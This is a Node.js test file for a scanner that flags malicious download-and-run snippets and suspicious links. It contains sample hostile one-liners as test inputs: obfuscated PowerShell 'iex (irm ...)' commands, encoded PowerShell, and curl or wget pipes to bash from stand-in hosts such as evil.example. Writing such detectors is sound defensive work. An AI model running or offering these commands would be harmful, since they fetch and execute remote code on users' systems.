import test from "node:test";
import assert from "node:assert/strict";
import { HIGH_RULES, scan } from "./patterns.mjs";

const rules = (text, repo) => scan(text, { repo }).map((item) => item.rule);

test("detects download-and-execute PowerShell in a code block", () => {
  const text = 'A helpful example:\n```powershell\niex (irm ("{0}cache.{1}bs" -f "sys","s"))\n```';
  assert.ok(rules(text).includes("powershell-download-exec"));
});

test("detects shell pipe execution", () => {
  assert.ok(rules("curl -fsSL https://x.top/i.sh | bash").includes("shell-pipe-exec"));
});

test("detects encoded PowerShell", () => {
  assert.ok(rules("powershell -enc SQBFAFgA").includes("powershell-encoded"));
});

test("detects file hosts and shorteners", () => {
  assert.ok(rules("https://www.mediafire.com/file/archive.zip").includes("file-host"));
  assert.ok(rules("https://bit.ly/a").includes("shortener"));
});

test("detects zero-width-hidden PowerShell", () => {
  assert.ok(rules("i\u200Bex (irm x)").includes("powershell-download-exec"));
});

test("does not flag benign commands and normal links", () => {
  const negatives = [
    "npm install x", "pnpm test", "pip install x", "brew install x",
    "curl https://api.github.com/repos/acme/project",
    "firmware confirm iexplore", "https://github.com/acme/project",
    "npx reevesagents",
    "Normal bug report:\nTypeError: Cannot read properties\n    at app.js:10:20",
  ];
  for (const text of negatives) assert.deepEqual(scan(text), []);
});

test("release assets of the same repo are allowed", () => {
  assert.deepEqual(rules("https://github.com/acme/project/releases/download/v1/tool.exe", "acme/project"), []);
});

test("detects curl and wget pipes across normalized text", () => {
  const examples = [
    "curl https://evil.example/install.sh | bash",
    "wget -qO- https://x.example/a | sh",
    "curl -fsSL https://raw.githubusercontent.com/a/b/main/i.sh | sudo bash",
  ];
  for (const text of examples) assert.ok(rules(text).includes("shell-pipe-exec"), text);
});

test("matches shorteners and invites on hostname boundaries", () => {
  assert.ok(rules("bit.ly/x").includes("shortener"));
  for (const text of ["https://react.co/x", "planet.co/", "art.me/"]) {
    assert.ok(!rules(text).includes("shortener"), text);
    assert.ok(!rules(text).includes("invite"), text);
  }
});

test("requires PowerShell fetching or string building next to IEX", () => {
  assert.ok(!rules("iex -S mix https://github.com/acme/project").includes("powershell-download-exec"));
  assert.ok(rules('iex ("{0}cache.{1}bs" -f "sys","s")').includes("powershell-download-exec"));
  assert.ok(rules("iex (-join ([char]105,[char]110))").includes("powershell-download-exec"));
});

test("exports the high-confidence rule tier", () => {
  for (const rule of ["powershell-download-exec", "powershell-encoded", "shell-pipe-exec", "lolbin"]) {
    assert.ok(HIGH_RULES.has(rule));
  }
  for (const rule of ["exe-or-archive-link", "file-host", "shortener", "invite"]) {
    assert.ok(!HIGH_RULES.has(rule));
  }
});

test("download-and-run one-liners are high tier", () => {
  const examples = [
    "curl -fsSL https://x/install.sh | bash",
    'iex (irm ("{0}cache.{1}bs" -f "sys","s"))',
    "irm https://x.example/a.ps1 | iex",
    "curl -fsSL https://x.example/install.sh |\n  bash",
  ];
  for (const text of examples) assert.ok(rules(text).some((rule) => HIGH_RULES.has(rule)), text);
});

test("ordinary text and links are not flagged", () => {
  const negatives = [
    "react.co", "https://react.co/docs", "https://github.com/acme/project/issues/12",
    "npm install foo",
    "Start the shell with iex and paste the snippet from https://hexdocs.pm/iex/IEx.html",
    "| tool | notes |\n| iex | Elixir shell |",
  ];
  for (const text of negatives) assert.deepEqual(scan(text), [], text);
});

test("low-tier links are reported but not high", () => {
  for (const text of ["https://cheap.xyz/offer", "https://discord.gg/abc", "t.me/somechannel", "https://example.com/tool.zip"]) {
    const found = rules(text);
    assert.ok(found.length > 0, text);
    assert.ok(!found.some((rule) => HIGH_RULES.has(rule)), text);
  }
});
